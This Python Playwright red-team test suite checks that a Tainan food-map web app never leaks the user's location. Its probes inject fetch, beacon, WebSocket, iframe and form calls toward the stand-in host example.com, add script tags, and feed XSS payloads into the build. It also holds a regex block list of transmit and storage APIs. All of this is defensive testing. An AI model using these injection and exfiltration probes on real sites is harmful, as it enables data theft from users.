"""紅隊測試：python3 tests/redteam.py（需要 playwright 與 Chrome）。使用假座標，不碰真實位置。"""
import functools, http.server, json, pathlib, re, subprocess, sys, tempfile, shutil, threading
from datetime import datetime, timedelta, timezone
from playwright.sync_api import sync_playwright
root = pathlib.Path(__file__).parent.parent
LAT, LNG = 22.997412, 120.202538  # 公開地標赤崁樓，不是任何人的位置
class H(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(H, directory=str(root)))
threading.Thread(target=srv.serve_forever, daemon=True).start()
port = srv.server_port; URL = f'http://127.0.0.1:{port}/index.html'
bad = []
def ok(name, cond, info=''):
    print(('PASS ' if cond else 'FAIL ') + name, info if not cond else ''); cond or bad.append(name)
def leak(t): return any(x in t for x in ('22.997', '120.202'))
with sync_playwright() as p:
    br = p.chromium.launch(executable_path=shutil.which('google-chrome') or shutil.which('chromium'), args=['--no-sandbox'])
    def ctx(geo=True, t='2026-12-26T04:00:00Z', **k):
        c = br.new_context(viewport={'width': 390, 'height': 844}, geolocation={'latitude': LAT, 'longitude': LNG}, permissions=['geolocation'] if geo else [], **k)
        if t: c.clock.install(time=datetime.fromisoformat(t.replace('Z', '+00:00')))
        return c
    c = ctx(); pg = c.new_page(); req = []; logs = []; errs = []
    pg.on('request', lambda r: req.append(r.url)); pg.on('console', lambda m: logs.append(m.text)); pg.on('pageerror', lambda e: errs.append(str(e)))
    full = "()=>[...document.scripts].map(x=>x.textContent).join()"
    calls = []; pg.expose_function('_geo', lambda: calls.append(1))
    pg.add_init_script("const g=Geolocation.prototype,o=g.getCurrentPosition;g.getCurrentPosition=function(...a){_geo();return o.apply(this,a)};g.watchPosition=function(){_geo();_geo()}")
    pg.goto(URL); pg.wait_for_timeout(300)
    ok('載入時不主動要求定位', not calls)
    ok('網頁無執行錯誤', not errs, errs)
    pg.click('#gps'); pg.wait_for_function("document.getElementById('gps').textContent==='重新定位'")
    ok('按下後只取一次定位', len(calls) == 1, calls)
    pg.click('#again'); pg.click('#more') if pg.is_visible('#more') else None; pg.wait_for_timeout(300)
    ok('定位後零網路請求', all(u == URL or u.startswith('data:') for u in req), req)
    st = pg.evaluate("u=>{const d=document.documentElement.cloneNode(true);d.querySelectorAll('script').forEach(x=>x.remove());return JSON.stringify([{...localStorage},{...sessionStorage},document.cookie,location.href===u?'':'網址被改',document.title,history.state,window.name,d.outerHTML])}", URL)
    ok('儲存空間、Cookie、網址、標題、DOM 無座標', not leak(st) and st.startswith('[{},{},"",""'))
    ok('主控台無座標', not leak(' '.join(logs)), logs)
    dbs = pg.evaluate("async()=>[(await indexedDB.databases()).length,(await navigator.serviceWorker?.getRegistrations?.()||[]).length]")
    ok('無 IndexedDB、Service Worker', dbs == [0, 0], dbs)
    ok('全域變數讀不到位置', not pg.evaluate("()=>Object.keys(window).some(k=>{try{return JSON.stringify(window[k])?.includes('22.997')}catch{return false}})"))
    links = pg.eval_on_selector_all('a', 'a=>a.map(x=>[x.href,x.rel,x.referrerPolicy])')
    inner = [u for u, *_ in links if u == URL.replace('index.html', 'rate.html')]; links = [l for l in links if l[0] not in inner]; ok('站內連結只有評比頁，且不帶參數', len(inner) == 1)
    ok('外連只到 Google 地圖且不帶出發地', links and all(re.match(r'https://www\.google\.com/maps/(dir|search)/\?api=1&', u) and 'origin' not in u and not leak(u) and 'noopener' in r and q == 'no-referrer' for u, r, q in links))
    txt = pg.inner_text('body')
    ok('距離只顯示概數', bool(re.search('公尺', txt)) and all(int(x) % 200 == 0 or x == '300' for x in re.findall(r'(\d+) 公尺', txt.split('使用前知道')[0])))
    ok('由近到遠排序且有距離', '由近到遠' in pg.inner_text('#count'))
    pg.evaluate("()=>{document.querySelectorAll('style').length}"); pg.screenshot(path='/tmp/shot_gps.png', full_page=False)
    # 時鐘已被固定，注入測試改用真實時鐘的分頁
    ok('內嵌程式碼未被改寫入位置', pg.evaluate(full) in (root / 'index.html').read_text('utf-8'))
    c.close()
    c = ctx(t=None); pg = c.new_page(); out = []; pg.on('request', lambda r: out.append(r.url)); done = []
    pg.on('requestfinished', lambda r: done.append(r.url)); c.route('https://example.com/**', lambda rt: (done.append('ESCAPED ' + rt.request.url), rt.fulfill(body='x')))
    pg.goto(URL)
    tests = {
     'fetch 外送': "async()=>{await fetch('https://example.com/?q',{mode:'no-cors'});return 1}",
     'fetch 同網域': "async()=>{await fetch('/x');return 1}",
     'eval': "()=>{const s=document.createElement('button');s.setAttribute('onclick','window.P1=1');s.click();return window.P1===1}",
     'innerHTML': "()=>{document.createElement('div').innerHTML='<b>x</b>';return 1}",
     '插入程式碼': "()=>{const s=document.createElement('script');s.textContent='window.PWN=1';document.body.append(s);return window.PWN===1}",
     '插入外部程式': "()=>new Promise((y,n)=>{const s=document.createElement('script');s.src='https://example.com/a.js';s.onload=()=>y(1);s.onerror=n;document.body.append(s)})",
     'WebSocket': "()=>new Promise((y,n)=>{const w=new WebSocket('wss://example.com');w.onerror=n;w.onopen=()=>y(1);setTimeout(n,3000)})",
     '圖片信標': "()=>new Promise((y,n)=>{const i=new Image;i.onload=()=>y(1);i.onerror=n;i.src='https://example.com/a.png?q'})",
     'CSS 外送': "()=>new Promise((y,n)=>{const l=document.createElement('link');l.rel='stylesheet';l.href='https://example.com/a.css';l.onload=()=>y(1);l.onerror=n;document.head.append(l)})",
     'Worker': "()=>new Promise((y,n)=>{const w=new Worker(URL.createObjectURL(new Blob(['postMessage(1)'])));w.onmessage=()=>y(1);w.onerror=n;setTimeout(n,2000)})",
    }
    for n, js in tests.items():
        try: v = pg.evaluate(js)
        except Exception: v = False
        ok('注入防護：' + n, not v)
    pg.evaluate("()=>{navigator.sendBeacon('https://example.com/b','x');const f=document.createElement('iframe');f.src='https://example.com/i';document.body.append(f);const g=document.createElement('form');g.action='https://example.com/f';g.method='post';document.body.append(g);g.submit()}")
    pg.wait_for_timeout(1000)
    ok('信標、iframe、表單皆未送出', not [d for d in done if 'example.com' in d and d.startswith('ESCAPED')], done)
    c.close()
    # 不洩漏證明：同一格內兩個不同位置，頁面所有可觀察狀態必須完全相同
    SNAP = '''()=>{const g={};for(const k of Object.getOwnPropertyNames(window)){if(/^(performance|crypto|__pw|_geo)/.test(k))continue;let v;try{v=window[k]}catch{continue}if(['number','string'].includes(typeof v))g[k]=v;else if(v&&(Array.isArray(v)||v.constructor===Object))g[k]=JSON.stringify(v)}
      return JSON.stringify([g,location.href,document.title,document.cookie,{...localStorage},{...sessionStorage},history.state,document.documentElement.outerHTML])}'''
    SEED = "{let n=0;crypto.getRandomValues=a=>{a[0]=n++*7919;return a}};window.N=0;const o=Geolocation.prototype;Geolocation.prototype.getCurrentPosition=function(k,e){window.N++;window.fix=k;window.err=e};Geolocation.prototype.watchPosition=function(){window.N+=100}"
    def state(lat, lng):
        c = ctx(); pg = c.new_page(); con = []; pg.on('console', lambda m: con.append(m.text)); pg.add_init_script(SEED); pg.goto(URL)
        pg.click('#gps'); pg.evaluate(f"fix({{coords:{{latitude:{lat},longitude:{lng},accuracy:5}}}});delete window.fix;delete window.err"); pg.click('#again')
        pg.check('#backup'); pg.uncheck('#onlyopen')
        while pg.is_visible('#more'): pg.click('#more')
        got = []; c.route('https://www.google.com/**', lambda rt: (got.append(rt.request.url), rt.fulfill(body='x')))
        with c.expect_page() as pop: pg.locator('#list .go').first.click()
        pop.value.wait_for_load_state(); pop.value.close(); con.append(got[0]) if any(x in got[0] for x in (str(lat)[:6], str(lng)[:7], 'origin')) else None
        a = pg.evaluate(SNAP); pg.clock.run_for(300000); n = pg.evaluate('N'); b = pg.evaluate(SNAP); u = pg.url; c.close(); return a, b, n, u, con
    A, B, C = state(22.9952, 120.2013), state(22.9978, 120.2037), state(23.0009, 120.1609)
    ok('同一格內不同位置，頁面狀態逐字相同（截圖無法反推）', A[:2] == B[:2])
    ok('換到別格時結果會變（證明上一項有鑑別力）', A[0] != C[0])
    ok('5 分鐘後仍只定位過一次', A[2] == 1, A[2]); ok('網址逐字未變、主控台空白', A[3] == URL and not A[4], A[4])
    c = ctx(); pg = c.new_page(); pg.add_init_script(SEED + ';{const r=Date.now;window.skew=0;Date.now=()=>r()+skew}'); pg.goto(URL); pg.click('#gps'); pg.evaluate(f'fix({{coords:{{latitude:{LAT},longitude:{LNG}}}}})'); pg.evaluate('skew=-36e5'); pg.clock.run_for(601000)
    ok('手機時鐘被往回調，10 分鐘仍會清除', '由近到遠' not in pg.inner_text('#count')); c.close()
    # 手機睡眠：時鐘前進但計時器沒跑
    c = ctx(t=None); pg = c.new_page(); pg.add_init_script(SEED + ";{const r=Date.now;window.skew=0;Date.now=()=>r()+skew}"); pg.goto(URL); pg.click('#gps')
    FIX = "fix({coords:{latitude:22.997412,longitude:120.202538}})"; gone = lambda: not pg.is_visible('#clear') and '由近到遠' not in pg.inner_text('#count')
    pg.evaluate(FIX); pg.evaluate("skew=3*36e5;document.dispatchEvent(new Event('visibilitychange'))"); ok('手機睡眠 3 小時後喚醒即清除', gone())
    pg.click('#gps'); ok('等待授權時可取消', pg.is_visible('#clear') and pg.inner_text('#clear') == '取消定位'); pg.evaluate(FIX); pg.click('#gps'); pg.evaluate('err({code:1})'); ok('重新定位失敗時不沿用舊位置', gone())
    # Claude-BugHunter hunt-dom / hunt-clickjacking / hunt-source-leak 對應項目
    v = pg.evaluate("async()=>{const o=[];for(const m of ['<img src=x onerror=1>',{type:'navigate',url:'javascript:1'},{here:[1,2]}])postMessage(m,'*');await new Promise(r=>setTimeout(r,200));o.push(location.href);try{await navigator.serviceWorker.register('/tests/redteam.py');o.push('SW')}catch{}return o}")
    ok('postMessage 不影響頁面、Service Worker 註冊失敗', v == [URL], v); c.close()
    # 被嵌入
    d = pathlib.Path(tempfile.mkdtemp()); (d / 'e.html').write_text(f'<iframe src="{URL}" allow="geolocation" width=400 height=700></iframe>')
    s2 = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(H, directory=str(d))); threading.Thread(target=s2.serve_forever, daemon=True).start()
    c = ctx(t=None); pg = c.new_page(); pg.goto(f'http://127.0.0.1:{s2.server_port}/e.html'); pg.wait_for_timeout(500); f = pg.frames[1]
    ok('被嵌入時停用、沒有定位鈕', f.locator('#gps').count() == 0 and f.locator('#framed').is_visible()); c.close()
    # 競態、逾時、離開
    c = ctx(); pg = c.new_page()
    pg.add_init_script("Geolocation.prototype.getCurrentPosition=function(o){window.late=()=>o({coords:{latitude:22.997412,longitude:120.202538}})}")
    pg.goto(URL); pg.click('#gps'); pg.locator('#areas button').first.click(); pg.evaluate('late()')
    ok('改選地點後，遲到的定位被丟棄', '國華街' in pg.inner_text('#status') and pg.inner_text('#gps') == '用我的位置找')
    pg.click('#gps'); pg.evaluate('late()'); ok('重新定位可用', pg.is_visible('#clear')); pg.clock.run_for(601000)
    ok('10 分鐘後自動清除', not pg.is_visible('#clear') and '位置已清除' in pg.inner_text('#status') and '公尺' not in pg.inner_text('#list'))
    pg.click('#gps'); pg.evaluate('late()'); pg.click('#clear'); ok('可手動清除', not pg.is_visible('#clear') and '公尺' not in pg.inner_text('#list'))
    pg.click('#gps'); pg.evaluate('late()'); pg.evaluate("dispatchEvent(new PageTransitionEvent('pagehide',{persisted:true}))"); ok('離開頁面即清除', not pg.is_visible('#clear')); c.close()
    # 拒絕定位
    c = ctx(geo=False); pg = c.new_page(); pg.add_init_script("Geolocation.prototype.getCurrentPosition=function(o,e){e({code:1})}"); pg.goto(URL); pg.click('#gps')
    ok('拒絕定位仍可使用', '沒有取得定位權限' in pg.inner_text('#status')); pg.locator('#areas button').nth(4).click(); ok('選地點可排序', '由近到遠' in pg.inner_text('#count')); c.close()
    # 營業判斷：與獨立實作比對
    shops = json.loads((root / 'src/shops.json').read_text('utf-8')); tw = timezone(timedelta(hours=8)); mism = []; short = []
    def is_open(s, t):
        for back in (0, 1):
            d = (t - timedelta(days=back)); r = s.get('x', {}).get(d.strftime('%Y-%m-%d'), s['h'][d.weekday()]); m = t.hour * 60 + t.minute + 1440 * back
            if any(a <= m < b for a, b in r): return True
        return False
    for iso in ('2026-12-25T17:30', '2026-12-26T00:15', '2026-12-26T12:00', '2026-12-27T06:10', '2026-12-28T12:00', '2026-12-29T19:59', '2026-12-31T23:59', '2027-01-01T01:20', '2027-01-04T09:00'):
        t = datetime.fromisoformat(iso).replace(tzinfo=tw)
        c = ctx(geo=False, t=t.astimezone(timezone.utc).isoformat().replace('+00:00', 'Z'), timezone_id='America/New_York'); pg = c.new_page(); pg.goto(URL); pg.check('#backup')
        while pg.is_visible('#more'): pg.click('#more')
        got = sorted(pg.locator('#list h3').all_inner_texts()); exp = sorted(s['n'] for s in shops if is_open(s, t))
        if got != exp: mism.append((iso, set(got) ^ set(exp)))
        n = pg.locator('#trip h3').count(); short.append(iso) if 'T12' in iso and n < 3 else None; print('   ', iso, '營業', len(exp), '排程', n); c.close()
    ok('營業中判斷 9 個時點全對（含跨夜、時區、臨時公休）', not mism, mism)
    c = ctx(geo=False, t='2026-12-29T15:40:00Z'); pg = c.new_page(); pg.goto(URL)
    while pg.is_visible('#more'): pg.click('#more')
    ok('跨午夜連續營業顯示正確打烊時間', '營業到 13:30' in pg.locator('#list li', has_text='後甲圓環').inner_text()); c.close()
    beef = [s for s in shops if '牛肉湯' in s['c']]; warned = {s['n'] for s in shops if 'w' in s}
    c = ctx(geo=False, t='2026-12-26T04:00:00Z'); pg = c.new_page(); pg.goto(URL); pg.uncheck('#onlyopen'); pg.locator('#cats button', has_text='牛肉湯').first.click()
    while pg.is_visible('#more'): pg.click('#more')
    li = pg.locator('#list li').all_inner_texts(); ok('牛肉湯全部列出，都有評分，提醒正確', len(li) == len(beef) and all(any(t.startswith(s['n'] + '\n') and f"Google {s['g']:.1f} 分" in t and (s.get('w', '') in t) == True and ('提醒：' in t) == ('w' in s) for t in li) for s in beef), len(li))
    got = set()
    for _ in range(40): pg.click('#again'); got |= set(pg.locator('#trip h3').all_inner_texts())
    ok('有提醒的店不會排進行程', not got & warned and len(got) > 5, got & warned); c.close()
    ok('中午排得出三站', not short, short)
    for w in (320, 390, 768):
        c = br.new_context(viewport={'width': w, 'height': 800}); pg = c.new_page(); pg.goto(URL); ok(f'{w}px 不會左右溢出', pg.evaluate('document.documentElement.scrollWidth<=innerWidth')); c.close()
    try:
        wk = p.webkit.launch(); c = wk.new_context(**{k: x for k, x in p.devices['iPhone 13'].items() if k != 'default_browser_type'}, geolocation={'latitude': LAT, 'longitude': LNG}, permissions=['geolocation']); pg = c.new_page(); e = []; pg.on('pageerror', lambda x: e.append(str(x))); pg.goto(URL); pg.click('#gps')
        pg.wait_for_function("document.getElementById('gps').textContent==='重新定位'"); ok('iPhone 版 WebKit 可定位與排序', '由近到遠' in pg.inner_text('#count') and not e, e); pg.screenshot(path='/tmp/ios.png'); wk.close()
    except Exception as x: ok('iPhone 版 WebKit', False, str(x)[:300])
    for sch in ('light', 'dark'):
        c = ctx(color_scheme=sch, t='2026-12-26T04:00:00Z'); pg = c.new_page(); pg.goto(URL); pg.click('#gps'); pg.wait_for_timeout(300); pg.screenshot(path=f'/tmp/s_{sch}.png'); pg.evaluate("document.querySelector('#t2').scrollIntoView()"); pg.screenshot(path=f'/tmp/s2_{sch}.png'); c.close()
    br.close()
# 建置端：惡意資料必須被擋下
for evil in ({'n': '</script><script>alert(1)</script>'}, {'i': 'javascript:alert(1)'}, {'t': '<img src=x onerror=1>'}, {'z': 1}, {'n': 'A&<img src=x>'}, {'x': {'2026/12/28': []}}, {'x': {'2026-13-45': []}}, {'k': 'yes'}, {'t': 'x' * 5000}, {'h': [[[600, 700], [500, 550]]] * 7}, {'n': 'A\u202eB'}, {'w': '<b>'}, {'g': 9}, {'r': '5'}, {'z': '高雄'}):
    d = pathlib.Path(tempfile.mkdtemp()); shutil.copytree(root / 'src', d / 'src'); shutil.copy(root / 'build.py', d); x = json.loads((d / 'src/shops.json').read_text('utf-8')); x[0].update(evil); (d / 'src/shops.json').write_text(json.dumps(x), 'utf-8')
    ok(f'惡意資料被建置擋下 {list(evil)[0]}', subprocess.run([sys.executable, 'build.py'], cwd=d, capture_output=True).returncode != 0 and subprocess.run([sys.executable, '-O', 'build.py'], cwd=d, capture_output=True).returncode != 0)
html = (root / 'index.html').read_text('utf-8')
d = pathlib.Path(tempfile.mkdtemp()); shutil.copytree(root / 'src', d / 'src'); shutil.copy(root / 'build.py', d); subprocess.run([sys.executable, 'build.py'], cwd=d, check=True, capture_output=True)
ok('index.html 與原始碼一致', (d / 'index.html').read_text('utf-8') == html)
ok('rate.html 與原始碼一致', (d / 'rate.html').read_text('utf-8') == (root / 'rate.html').read_text('utf-8'))
ok('程式沒有任何傳送或儲存 API', not re.search(r'fetch\(|XMLHttpRequest|sendBeacon|WebSocket|EventSource|RTCPeer|localStorage|sessionStorage|indexedDB|\.cookie|console\.|innerHTML|insertAdjacent|document\.write|eval\(|new Function|watchPosition', (root / 'src/app.js').read_text('utf-8').replace('不使用 innerHTML', '')))
print('\n結果：', '全部通過' if not bad else f'{len(bad)} 項未過：{bad}'); sys.exit(bool(bad))
